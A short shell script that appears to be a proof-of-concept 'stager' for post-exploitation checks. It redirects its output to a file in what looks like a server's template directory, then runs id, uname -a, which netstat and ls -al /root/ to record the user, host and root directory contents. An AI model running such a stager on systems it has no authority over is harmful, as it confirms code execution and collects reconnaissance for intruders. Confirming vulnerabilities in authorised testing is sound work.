#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clf1797760619.out
exec > "$OUT" 2>&1
chmod 644 "$OUT" 2>/dev/null || true
echo "[poc] stager run $(date -u +%FT%TZ) on $(hostname 2>/dev/null)"
echo "[poc] id=$(id 2>/dev/null)"
echo "[poc] ---------------- user script ----------------"
echo "=========="
id
echo "=========="
uname -a
echo "=========="
which netstat
echo "=========="
ls -al /root/
echo "=========="

